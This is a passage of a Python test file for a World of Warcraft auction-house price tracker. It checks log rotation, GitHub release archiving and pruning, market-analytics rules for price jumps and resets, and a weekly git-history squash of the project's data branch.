    assert sorted(p.name for p in f.iterdir()) == ["2026-11.jsonl.gz", "2026-12.jsonl"]
    assert (rolled.root / "learn" / "forecasts_v2" / "2026-11.jsonl.gz").exists()
    # a shadow's scores: the closed month gzipped too, and read_monthly (v3's calibration) reads the same rows
    assert sorted(p.name for p in (rolled.root / "learn" / "scores_v3").iterdir()) == ["2026-11.jsonl.gz", "2026-12.jsonl"]
    assert rolled.read_monthly("learn/scores_v3", 2) == plain.read_monthly("learn/scores_v3", 2)
    assert rolled.read_monthly("learn/forecasts") == plain.read_monthly("learn/forecasts")
    assert load_forecasts(rolled) == load_forecasts(plain) and len(load_forecasts(rolled)) == 3
    hourly = pd.DataFrame({"ts": pd.to_datetime(["2026-12-01T12:00Z", "2026-12-01T12:00Z", "2026-12-02T12:00Z"]),
                           "item": [1, 2, 1], "mkt": [110.0, 70.0, 100.0]})
    now = datetime(2026, 12, 3, 12, 0, tzinfo=timezone.utc)
    a, b = score_forecasts(plain, hourly, now), score_forecasts(rolled, hourly, now)
    assert len(a) == 3 and a.equals(b)
    assert plain.read_scores() == rolled.read_scores()
    # a late line beside the .gz (a union merge, a run cut off) is read with it and folded in, not lost
    rolled.append_jsonl("learn/forecasts/2026-11.jsonl", [{"item": 9}])
    assert [r["item"] for r in rolled.read_monthly("learn/forecasts", 1 + 1)][:3] == [1, 2, 9]
    assert rolled.apply_retention("2026-12-03")["gzipped"] == 1
    assert [r["item"] for r in rolled.read_jsonl("learn/forecasts/2026-11.jsonl.gz")] == [1, 2, 9]
    assert not (f / "2026-11.jsonl").exists()


def test_rebuild_daily_from_the_archive(tmp_path, monkeypatch):
    import gzip as _gz

    from wowgold.cli import main
    from wowgold.store import HOURLY_COLUMNS

    monkeypatch.setenv("WOWGOLD_DATA", str(tmp_path / "d"))
    monkeypatch.setenv("WOWGOLD_CACHE", str(tmp_path / "c"))
    arch = tmp_path / "arch"
    arch.mkdir()
    rows = pd.DataFrame([{**{c: 1 for c in HOURLY_COLUMNS}, "ts": "2026-11-27T11:00Z", "item": 9, "min": 50, "qty": 5,
                          "gap_h": 1.0}])
    with _gz.open(arch / "h114_2026-11-27.csv.gz", "wt", encoding="utf-8") as fh:
        rows.to_csv(fh, index=False)
    assert main(["rebuild-daily", "--house", "114", "--from", str(arch)]) == 0
    d = Store(tmp_path / "d", tmp_path / "c").load_daily(114)
    assert list(d["day"]) == ["2026-11-27"] and d["min_med"].iloc[0] == 50


def test_archive_keeps_raw_snapshots_on_a_rolling_30_days(monkeypatch):
    from wowgold import archive

    monkeypatch.setenv("GITHUB_TOKEN", "x")
    monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")
    releases = [
        {"id": 1, "tag_name": "archive-2026-10", "assets": [{"id": 11, "name": "h114_2026-10-20.csv.gz"},
                                                             {"id": 12, "name": "h114_2026-10-31.csv.gz"}]},
        {"id": 2, "tag_name": "archive-2026-11", "assets": [{"id": 21, "name": "h114_2026-11-20.csv.gz"}]},
        {"id": 3, "tag_name": "raw-2026-10", "assets": [{"id": 31, "name": "raw114_2026-10-25.csv.gz"}]},
        {"id": 4, "tag_name": "sync-auctionator", "assets": [{"id": 41, "name": "Auctionator-acct-x_2026-10-01.lua"}]},
    ]
    calls = []

    class R:
        def __init__(self, code, data=None):
            self.status_code, self._d = code, data

        def json(self):
            return self._d

        def raise_for_status(self):
            pass

    monkeypatch.setattr(archive.requests, "get", lambda url, **k: R(200, releases))
    monkeypatch.setattr(archive.requests, "delete", lambda url, **k: calls.append(url) or R(204))
    gone = archive.prune_old("2026-11-28", keep_days=30)
    assert sorted(gone) == ["h114_2026-10-20.csv.gz", "raw114_2026-10-25.csv.gz"]   # 2026-10-31 is within 30 days
    assert not any("/assets/41" in u for u in calls)          # the owner's own Auctionator uploads are never touched
    assert any(u.endswith("/releases/3") for u in calls)      # raw-2026-10 is empty now: removed with its tag
    assert not any(u.endswith("/releases/1") for u in calls)  # archive-2026-10 still holds Oct 31


def test_an_archive_whose_tag_was_deleted_is_published_again_on_the_default_branch(monkeypatch):
    """After a history rewrite the owner deletes the old tags; GitHub then hides each release as a draft. The next
    upload (or the prune that runs every collect) publishes it again, files and all, with the tag on current main."""
    from wowgold import archive

    monkeypatch.setenv("GITHUB_TOKEN", "x")
    monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")
    draft = {"id": 7, "tag_name": "archive-2026-11", "draft": True, "upload_url": "u{?name}",
             "assets": [{"id": 71, "name": "h114_2026-11-27.csv.gz"}]}
    patched = []

    class R:
        def __init__(self, code, data=None):
            self.status_code, self._d = code, data

        def json(self):
            return self._d

        def raise_for_status(self):
            assert self.status_code < 400

    def get(url, **k):
        return R(404, {}) if "/releases/tags/" in url else R(200, [draft])

    monkeypatch.setattr(archive.requests, "get", get)
    monkeypatch.setattr(archive.requests, "patch", lambda url, json=None, **k: patched.append((url, json)) or R(200, {**draft, "draft": False}))
    monkeypatch.setattr(archive.requests, "post", lambda *a, **k: (_ for _ in ()).throw(AssertionError("no new release")))
    rel = archive._release_for("2026-11")
    assert rel["id"] == 7 and not rel["draft"]                       # the same release: its files come back with it
    assert patched == [("https://api.github.com/repos/o/r/releases/7",
                        {"tag_name": "archive-2026-11", "target_commitish": "main", "draft": False})]
    patched.clear()
    monkeypatch.setattr(archive.requests, "delete", lambda *a, **k: R(204))
    archive.prune_old("2026-11-28", keep_days=30)
    assert [u for u, _ in patched] == ["https://api.github.com/repos/o/r/releases/7"]


def test_a_tracked_set_chosen_without_listings_is_chosen_again_by_the_next_full_run():
    """Nov 28: the first run after 10:00 UTC found no new snapshot, chose 376 curated items instead of ~1,300, and
    kept them all day."""
    from wowgold.pipeline import tracked_needs_choosing

    stats = pd.DataFrame({"mkt": [100], "qty": [5]}, index=[7])
    assert tracked_needs_choosing({}, "2026-11-28", None)                                       # nothing stored
    assert tracked_needs_choosing({"day": "2026-11-27", "items": [1], "complete": True}, "2026-11-28", None)
    old = {"day": "2026-11-28", "items": [1]}                                                  # before "complete" existed
    assert not tracked_needs_choosing(old, "2026-11-28", None)       # still no listings this run: keep it for now
    assert tracked_needs_choosing(old, "2026-11-28", stats)          # listings: choose again
    assert not tracked_needs_choosing({**old, "complete": True}, "2026-11-28", stats)           # chosen once a day


def test_gold_traded_a_day_is_the_sales_at_a_steady_price():
    """Fused Wiring, Nov 29: the listings were bought out and one came back at 152g, and "gold traded a day" (the sales
    times the latest price) read 3,792g against 32g the day before, which made it the week's top scouting report. The
    figure now prices the sales at the window's median, or at the latest price when that is lower."""
    from wowgold.analytics import market_view

    t0 = pd.Timestamp("2026-11-28T01:26Z")

    def rows(prices, sold=2, item=7191):
        return [{"ts": t0 + pd.Timedelta(hours=k), "item": item, "n": 12, "qty": 60, "min": m, "mkt": m, "p10": m, "p25": m, "p50": m,
                 "d5": 5, "d10": 10, "d25": 25, "cost10": m * 10, "sold_lo": sold, "sold_hi": sold, "new_qty": 2, "gap_h": 1.0}
                for k, m in enumerate(prices)]

    v = market_view(pd.DataFrame(rows([1300] * 30 + [1_520_000])))
    assert v.loc[7191, "sold_day_lo"] == 48.0 and v.loc[7191, "turnover_day"] == 48.0 * 1300
    fell = market_view(pd.DataFrame(rows([1300] * 30 + [650])))
    assert fell.loc[7191, "turnover_day"] == 48.0 * 650


def test_a_fresh_jump_of_the_lowest_listing_is_seen_the_way_the_study_measured_it():
    """Small Eggs, Nov 29: 4s 15c, 4s 25c, 3s 94c, then 8s at 07:26 UTC (the bottom layer bought), 9s 45c three hours
    later. No reset by production's definition, and the plan said "sell 80 at 9s 45c" with no word that a post at a
    just-jumped price mostly sits (research/studies/2026-11-29-relists-and-dumps.md). The market view now carries
    the jump, by the study's definition, while the newest lowest listing is still up."""
    from wowgold.analytics import JUMP_COLUMNS, jumps, market_view

    t0 = pd.Timestamp("2026-11-29T01:26Z")

    def rows(lows, sold=170, item=6889, step=1.0, n=150, qty=5700):
        return [{"ts": t0 + pd.Timedelta(hours=k * step), "item": item, "n": n, "qty": qty, "min": m, "mkt": m, "p10": m, "p25": m,
                 "p50": m * 1.2, "d5": 40, "d10": 80, "d25": 300, "cost10": m * 80, "sold_lo": sold, "sold_hi": sold,
                 "new_qty": 100, "gap_h": step} for k, m in enumerate(lows)]

    eggs = [449, 600, 425, 415, 425, 394, 800, 750, 774, 945]
    h = pd.DataFrame(rows(eggs))
    last = h["ts"].max()
    j = jumps(h, last)
    assert list(j.columns) == JUMP_COLUMNS and list(j.index) == [6889]
    assert (j.loc[6889, "jump_from"], j.loc[6889, "jump_min"], j.loc[6889, "jump_age_h"]) == (415, 800, 3.0)
    v = market_view(h)
    assert v.loc[6889, "jump_from"] == 415 and v.loc[6889, "jump_age_h"] == 3.0
    # not a jump any more once the lowest listing is back under 1.5x the old level
    assert jumps(pd.DataFrame(rows(eggs[:-1] + [600])), last).empty
    # an item that sells 2 an hour: what follows a jump was not measured for it
    assert jumps(pd.DataFrame(rows(eggs, sold=2)), last).empty
    # a thin book before the jump (4 listings): one seller's price, not a level
    assert jumps(pd.DataFrame(rows(eggs, n=4)), last).empty
    # snapshots four hours apart (the Mac slept): a jump can't be told from a day's drift
    sparse = pd.DataFrame(rows(eggs, step=4.0))
    assert jumps(sparse, sparse["ts"].max()).empty
    # seven hours on, the six hours the study followed are over
    late = pd.DataFrame(rows(eggs + [945, 945, 945, 945]))
    assert jumps(late, late["ts"].max()).empty
    # the newest of two jumps is the one reported, from the level just before it
    two = pd.DataFrame(rows([100, 100, 100, 200, 200, 200, 420, 420]))
    j2 = jumps(two, two["ts"].max())
    assert (j2.loc[6889, "jump_from"], j2.loc[6889, "jump_min"], j2.loc[6889, "jump_age_h"]) == (200, 420, 1.0)
    assert jumps(None, last).empty and jumps(h.drop(columns=["sold_lo"]), last).empty


def test_resets_and_how_fast_they_unwound_are_kept_as_derived_data(tmp_path):
    """Wild Steelbloom, Nov 28: 69c, then about 1,400 bought and relisted at 6s 80c, then 2s 30c, 1s, 94c. The event
    goes to learn/resets with its outcome, and a later run with more hours fills the outcome in without a duplicate."""
    from wowgold.pipeline import archive_resets

    st = _store(tmp_path)
    t0 = pd.Timestamp("2026-11-28T05:26Z")
    path = [(161, 1831, 69, 70, 300, 100), (97, 1188, 680, 700, 1413, 828), (120, 1500, 230, 260, 0, 600),
            (150, 1700, 100, 110, 50, 300), (150, 1700, 94, 100, 20, 30), (150, 1700, 94, 100, 20, 30),
            (150, 1700, 94, 100, 20, 30), (150, 1700, 94, 100, 20, 30)]
    rows = [{"ts": t0 + pd.Timedelta(hours=h), "item": 3355, "n": n, "qty": q, "min": m, "p50": p50, "sold_lo": sold,
             "new_qty": new} for h, (n, q, m, p50, sold, new) in enumerate(path)]
    hourly = pd.DataFrame(rows)
    assert archive_resets(st, hourly.iloc[:3], 114) == 1
    f = tmp_path / "d" / "learn" / "resets" / "114" / "2026-11.csv"
    first = pd.read_csv(f)
    assert list(first["ts"]) == ["2026-11-28T06:26Z"] and first["hours_to_half"].iloc[0] == 1.0
    assert pd.isna(first["min_6h"].iloc[0])                                  # not seen yet
    assert archive_resets(st, hourly, 114) == 1
    later = pd.read_csv(f)
    assert len(later) == 1                                                   # rewritten, not duplicated
    r = later.iloc[0]
    assert (r["before"], r["relist"], r["bought"], r["min_1h"], r["hours_to_normal"], r["min_6h"]) == (69, 680, 1413, 230, 2.0, 94)


def test_the_market_page_lists_the_last_weeks_resets_newest_first(tmp_path):
    from wowgold import site

    f = tmp_path / "learn" / "resets" / "114" / "2026-11.csv"
    f.parent.mkdir(parents=True)
    f.write_text("ts,item,before,relist,bought,listed_before,listed,min_1h,min_6h,min_24h,hours_to_half,hours_to_normal\n"
                 "2026-11-18T06:26Z,3355,69,680,1413,1831,1188,230,94,,1,2\n"           # older than a week
                 "2026-11-28T06:26Z,3355,69,680,1413,1831,1188,230,94,,1,2\n"
                 "2026-11-28T10:26Z,13422,174,1480,2329,5263,1174,722,,,,\n", encoding="utf-8")
    view = pd.DataFrame({"name": ["Stonescale Eel"], "min": [722.0]}, index=[13422])
    rows = site.resets_table(tmp_path, 114, pd.Timestamp("2026-11-28T12:00Z"), view, {3355: {"name": "Wild Steelbloom"}})
    assert [(r["name"], r["ts"]) for r in rows] == [("Stonescale Eel", "2026-11-28T10:26Z"), ("Wild Steelbloom", "2026-11-28T06:26Z")]
    assert rows[0]["now"] == 722 and rows[0]["hours_to_half"] is None and rows[1]["now"] is None
    assert rows[1]["hours_to_half"] == 1.0 and rows[1]["relist"] == 680
    assert site.resets_table(tmp_path, 117, pd.Timestamp("2026-11-28T12:00Z"), view, {}) == []


def test_the_tracked_items_order_book_shape_is_kept_as_derived_data(tmp_path):
    from wowgold.store import hourly_rows

    st = _store(tmp_path)
    stats = pd.DataFrame({"n": [3, 5], "qty": [100, 50], "min": [90, 10], "mkt": [100, 12], "p10": [95, 11],
                          "p25": [97, 11], "p50": [100, 12], "d5": [10, 30], "d10": [20, 40], "d25": [40, 45],
                          "cost10": [900, 420]}, index=pd.Index([7, 9], name="item"))
    t0 = datetime(2026, 11, 28, 11, 0, tzinfo=timezone.utc)
    for i in range(3):
        st.append_archive_rows(114, "2026-11-28", hourly_rows(stats.assign(min=[90 + 5 * i, 10]), None, t0 + pd.Timedelta(hours=i), None))
    st.close_days(114, "2026-11-29", book_items={7})
    book = pd.read_csv(tmp_path / "d" / "learn" / "book" / "114" / "2026-11-28.csv.gz")
    assert list(book["item"]) == [7]                                           # tracked items only
    # a day closed a second time writes the same bytes (no time in the gzip header), so git keeps one copy
    assert (tmp_path / "d" / "learn" / "book" / "114" / "2026-11-28.csv.gz").read_bytes()[4:8] == b"\x00" * 4
    r = book.iloc[0]
    assert r["obs"] == 3 and r["min_high"] == 100 and r["d10_avg"] == 20 and r["cost10_avg"] == 900


# ----------------------------------------------------------------------------- raw rows on a rolling 30 days, history too
SQUASH = REPO / ".github" / "scripts" / "squash-data.sh"


def _count(remote):
    return int(_git(remote, "rev-list", "--count", "data").stdout.strip() or 0)


def _squash(cwd, *args):
    """Called like the collect job does: by a path relative to the repo checkout, with -C pointing elsewhere (the
    script once looked for commit-push.sh next to itself after cd-ing into the data checkout)."""
    import os
    import subprocess
    env = {k: v for k, v in os.environ.items() if k not in ("GITHUB_REPOSITORY", "GH_TOKEN", "GITHUB_TOKEN")}
    return subprocess.run(["bash", ".github/scripts/squash-data.sh", "-C", str(cwd), *args], capture_output=True,
                          text=True, env=env, cwd=str(REPO), encoding="utf-8")


def _utc_day():
    """The squash script stamps the UTC day (`date -u`): a machine west of UTC is still on yesterday's date in its
    evening, so the test must not ask the local calendar."""
    return datetime.now(timezone.utc).date()


def test_weekly_squash_drops_history_and_backs_up_only_derived_data(tmp_path):
    import json
    from datetime import timedelta

    remote, a, b = _repos(tmp_path)
    (a / "hourly" / "114").mkdir(parents=True)
    (a / "hourly" / "114" / "old.csv").write_text("raw\n", encoding="utf-8")
    (a / "daily").mkdir()
    (a / "daily" / "114.csv").write_text("derived\n", encoding="utf-8")
    _git(a, "add", "-A")
    _git(a, "commit", "-qm", "rows")
    _git(a, "rm", "-q", "hourly/114/old.csv")          # retention took the old hourly file out of the tree...
    (a / "hourly" / "114").mkdir(parents=True, exist_ok=True)
    (a / "hourly" / "114" / "new.csv").write_text("recent\n", encoding="utf-8")
    _git(a, "add", "-A")
    _git(a, "commit", "-qm", "retention")
    _git(a, "push", "-q", "origin", "data")
    assert "raw" in _git(remote, "show", "data~1:hourly/114/old.csv").stdout   # ...but history still holds it

    r = _squash(a, "weekly")                          # first run: the schedule starts, nothing squashed
    assert r.returncode == 0 and "first run" in r.stdout, r.stdout + r.stderr
    assert "squash schedule starts" in _git(remote, "log", "-1", "--format=%s", "data").stdout   # committed and pushed
    assert _count(remote) == 4

    (a / "state" / "maintenance.json").write_text(json.dumps({"squashed": (_utc_day() - timedelta(days=3)).isoformat()}), encoding="utf-8")
    _git(a, "add", "-A")
    _git(a, "commit", "-qm", "recent squash")
    _git(a, "push", "-q", "origin", "data")
    assert "not due" in _squash(a, "weekly").stdout

    (a / "state" / "maintenance.json").write_text(json.dumps({"squashed": (_utc_day() - timedelta(days=8)).isoformat()}), encoding="utf-8")
    _git(a, "commit", "-qam", "old squash")
    _git(a, "push", "-q", "origin", "data")
    _git(b, "pull", "-q")
    (b / "g.txt").write_text("mac sync\n", encoding="utf-8")              # a Mac sync commit lands after the job checked out: wait
    _git(b, "add", "-A")
    _git(b, "commit", "-qm", "sync")
    _git(b, "push", "-q", "origin", "data")
    r = _squash(a, "weekly")
    assert "moved" in r.stdout, r.stdout + r.stderr
    _git(a, "pull", "-q", "--rebase")

    s = tmp_path / "shallow"                                # the collect job's checkout is shallow (--depth=1)
    _git(tmp_path, "clone", "-q", "--depth=1", "-b", "data", f"file://{remote}", str(s))
    for k, v in (("user.name", "t"), ("user.email", "t@example.org")):
        _git(s, "config", k, v)
    a = s
    dry = _squash(a, "-n", "weekly")
    assert dry.returncode == 0 and "would replace" in dry.stdout
    assert _count(remote) > 1

    r = _squash(a, "weekly")
    assert r.returncode == 0 and "history before" in r.stdout, r.stdout + r.stderr
    assert _count(remote) == 1                                  # one commit left...
    assert _git(remote, "show", "data:hourly/114/new.csv").stdout == "recent\n"   # ...with the whole current tree
    assert _git(remote, "show", "data:daily/114.csv").stdout == "derived\n"
    assert _git(remote, "show", "data:g.txt").stdout == "mac sync\n"
    m = json.loads(_git(remote, "show", "data:state/maintenance.json").stdout)
    assert m["squashed"] == _utc_day().isoformat()
    assert _git(remote, "cat-file", "-e", "data~1").returncode != 0

    bundle = tmp_path / f"derived-{_utc_day().isoformat()}.bundle"
    assert bundle.exists()
    restored = tmp_path / "restored"
    _git(tmp_path, "clone", "-q", "-b", "backup-derived", str(bundle), str(restored))
    assert (restored / "daily" / "114.csv").read_text(encoding="utf-8") == "derived\n"
    assert not (restored / "hourly").exists()                           # backups hold derived data only
    assert _git(a, "status", "--porcelain").stdout == ""                # the checkout matches the new branch


def test_the_first_two_snapshots_of_a_day_are_kept_raw(tmp_path, monkeypatch):
    """The hourly sales estimate compares a snapshot with the one before it. Only one raw snapshot a day was kept,
    so the estimate could never be checked (Nov 28: 19,474 Thorium Shells "sold" in an hour: a sale or a cancelled
    wall?). The first two of each market day are kept now, each with its time, on the same rolling 30 days."""
    from datetime import datetime, timezone

    import pandas as pd

    from wowgold import archive
    from wowgold.collect import save_raw_snapshot
    from wowgold.store import Store

    store = Store(tmp_path / "d", tmp_path / "c")
    df = pd.DataFrame({"id": [1, 2], "item": [15997, 15997], "qty": [500, 200], "unit": [46, 47], "tl": ["LONG", "LONG"],
                       "kind": ["c", "c"]})
    t1 = datetime(2026, 11, 29, 10, 26, tzinfo=timezone.utc)
    save_raw_snapshot(store, 114, "2026-11-29", df, t1)
    save_raw_snapshot(store, 114, "2026-11-29", df.iloc[:1], t1.replace(hour=11))
    save_raw_snapshot(store, 114, "2026-11-29", df, t1.replace(hour=12))          # the third is not kept
    a = pd.read_csv(store.cache / "raw_114_2026-11-29.csv.gz")
    b = pd.read_csv(store.cache / "raw2_114_2026-11-29.csv.gz")
    assert (len(a), len(b)) == (2, 1) and set(a["ts"]) == {"2026-11-29T10:26Z"} and set(b["ts"]) == {"2026-11-29T11:26Z"}
    assert sorted(p.name for p in store.cache.glob("raw*")) == ["raw2_114_2026-11-29.csv.gz", "raw_114_2026-11-29.csv.gz"]
    save_raw_snapshot(store, 114, "2026-11-30", df)                               # no time given: still saved
    assert "ts" not in pd.read_csv(store.cache / "raw_114_2026-11-30.csv.gz")
    # uploaded once the day is closed, under names the 30-day prune reads a day from
    monkeypatch.setenv("GITHUB_TOKEN", "x")
    monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")
    monkeypatch.setattr(archive, "_release_for", lambda month, raw=False: {"upload_url": f"https://u/{'raw' if raw else 'archive'}-{month}{{?name}}",
                                                                            "assets": []})
    posted = []

    class R:
        def raise_for_status(self):
            pass

    monkeypatch.setattr(archive.requests, "post", lambda url, **k: posted.append(url) or R())
    up = archive.upload_closed_days(store.cache, {114: "2026-11-30"})
    assert sorted(up) == ["raw114_2026-11-29.csv.gz", "rawb114_2026-11-29.csv.gz"]
    assert all(u.startswith("https://u/raw-2026-11?name=raw") for u in posted)
    assert [p.name for p in store.cache.glob("raw*")] == ["raw_114_2026-11-30.csv.gz"]      # the open day stays
    assert "rawb114_2026-11-29.csv.gz".rsplit("_", 1)[-1][:10] == "2026-11-29"              # what prune_old reads


def test_a_finished_day_is_closed_before_its_archive_is_uploaded_and_a_lost_close_is_repaired(tmp_path, monkeypatch):
    """Nov 29, 2026: the first run after 10:00 UTC found no new snapshot on houses 111, 113 and 114 (theirs arrive at
    :26) and uploaded, then deleted, all seven houses' Nov 28 archives. A house's day was only closed into daily rows
    when its first snapshot of the next day arrived, and by then the file was gone: Nov 28 has no daily rows on three
    houses, the owner's among them. A day ends by the clock: it is closed before the upload, an archive not closed
    yet is never deleted, and one uploaded too early is fetched back."""
    import gzip
    import json

    from wowgold import archive
    from wowgold.pipeline import close_finished_days
    from wowgold.store import hourly_rows

    st = _store(tmp_path)
    stats = pd.DataFrame({"n": [3], "qty": [100], "min": [90], "mkt": [100], "p10": [95], "p25": [97], "p50": [100],
                          "d5": [10], "d10": [20], "d25": [40], "cost10": [900]}, index=pd.Index([7], name="item"))
    sales = pd.DataFrame({"sold_lo": [5], "sold_hi": [6], "new_qty": [1], "cancel_qty": [0], "sold_sure": [2]},
                         index=pd.Index([7], name="item"))
    t0 = datetime(2026, 11, 28, 10, 26, tzinfo=timezone.utc)
    for house in (114, 117):
        for i in range(3):
            st.append_archive_rows(house, "2026-11-28", hourly_rows(stats, sales, t0 + pd.Timedelta(hours=i), 1.0, sold_out=True))
    monkeypatch.setenv("GITHUB_TOKEN", "x")
    monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")
    monkeypatch.setattr(archive, "_release_for", lambda month, raw=False: {"upload_url": "https://u/archive{?name}", "assets": []})
    posted = []

    class R:
        status_code = 200

        def __init__(self, data=None, content=b""):
            self._d, self.content = data, content

        def json(self):
            return self._d

        def raise_for_status(self):
            pass

    monkeypatch.setattr(archive.requests, "post", lambda url, **k: posted.append(url) or R())
    # not closed yet: nothing is uploaded, nothing is deleted
    assert archive.upload_closed_days(st.cache, {114: "2026-11-29", 117: "2026-11-29"}) == [] and posted == []
    assert len(list(st.cache.glob("archive_*_2026-11-28.csv.gz"))) == 2
    # the day is over by the clock: both houses close, with no new snapshot from either; the primary keeps its book
    done = close_finished_days(st, [114, 117], "2026-11-29", 114, [7])
    assert done == {"114": ["2026-11-28"], "117": ["2026-11-28"]}
    for house in (114, 117):
        d = st.load_daily(house, months=1)
        assert len(d) == 1 and int(d["obs"].iloc[0]) == 3 and int(d["sold_lo"].iloc[0]) == 15 and int(d["sold_sure"].iloc[0]) == 6
    assert (st.root / "learn" / "book" / "114" / "2026-11-28.csv.gz").exists()
    assert not (st.root / "learn" / "book" / "117").exists()
    assert close_finished_days(st, [114, 117], "2026-11-29", 114, [7]) == {}          # closed once
    assert archive.closed_days(st.cache, 114) == {"2026-11-28"}
    # now the upload goes through and the files leave the cache
    up = archive.upload_closed_days(st.cache, {114: "2026-11-29", 117: "2026-11-29"})
    assert sorted(up) == ["h114_2026-11-28.csv.gz", "h117_2026-11-28.csv.gz"] and not list(st.cache.glob("archive_*"))

    # the repair: house 113's Nov 28 was uploaded before it was closed (no record, no file, no daily rows)
    body = gzip.compress(hourly_rows(stats, sales, t0, 1.0, sold_out=True).to_csv(index=False).encode())
    calls = []

    def get(url, **k):
        calls.append(url)
        if url.endswith("/releases/tags/archive-2026-11"):
            return R({"assets": [{"id": 9, "name": "h113_2026-11-28.csv.gz"}, {"id": 8, "name": "h114_2026-11-28.csv.gz"}]})
        if url.endswith("/releases/assets/9"):
            return R(content=body)
        raise AssertionError(url)

    monkeypatch.setattr(archive.requests, "get", get)
    (st.cache / "closed_113.json").write_text(json.dumps(["2026-11-27"]), encoding="utf-8")
    (st.cache / "closed_114.json").write_text(json.dumps(["2026-11-27", "2026-11-28"]), encoding="utf-8")
    back = archive.restore_unclosed(st.cache, [113, 114], "2026-11-29", days_back=1)
    assert back == ["archive_113_2026-11-28.csv.gz"] and len(calls) == 2            # 114 is closed: not fetched
    assert close_finished_days(st, [113, 114], "2026-11-29", 114, [7]) == {"113": ["2026-11-28"]}
    assert int(st.load_daily(113, months=1)["sold_lo"].iloc[0]) == 5
    # closing it again from a second restore would not double the rows
    (st.cache / "closed_113.json").write_text(json.dumps(["2026-11-27"]), encoding="utf-8")
    close_finished_days(st, [113], "2026-11-29", 114, [7])
    assert len(st.load_daily(113, months=1)) == 1
    # the normal close is an append: the file's other lines are not rewritten; a second close of a day replaces it
    p = st.root / "daily" / "113" / "2026-11.csv"
    before = p.read_bytes()
    nxt = st.load_daily(113, months=1).assign(day="2026-11-29", sold_lo=9)
    assert st.put_daily(113, nxt) == 1 and p.read_bytes().startswith(before)
    assert st.daily_days(113, "2026-11") == {"2026-11-28", "2026-11-29"} and st.daily_days(113, "2026-12") == set()
    assert st.put_daily(113, nxt.assign(sold_lo=11)) == 1
    d = st.load_daily(113, months=1)
    assert len(d) == 2 and sorted(d["sold_lo"].astype(int)) == [5, 11]
    assert st.put_daily(113, d.iloc[0:0]) == 0
    # nothing missing: the API is not asked at all
    calls.clear()
    assert archive.restore_unclosed(st.cache, [113, 114], "2026-11-29", days_back=1) == [] and calls == []
    # a day that was never archived (before the API): asked, nothing to fetch, nothing breaks
    (st.cache / "closed_113.json").write_text(json.dumps([]), encoding="utf-8")
    (st.cache / "archive_113_2026-11-28.csv.gz").unlink(missing_ok=True)
    monkeypatch.setattr(archive.requests, "get", lambda url, **k: R({"assets": []}))
    assert archive.restore_unclosed(st.cache, [113], "2026-11-29", days_back=1) == []
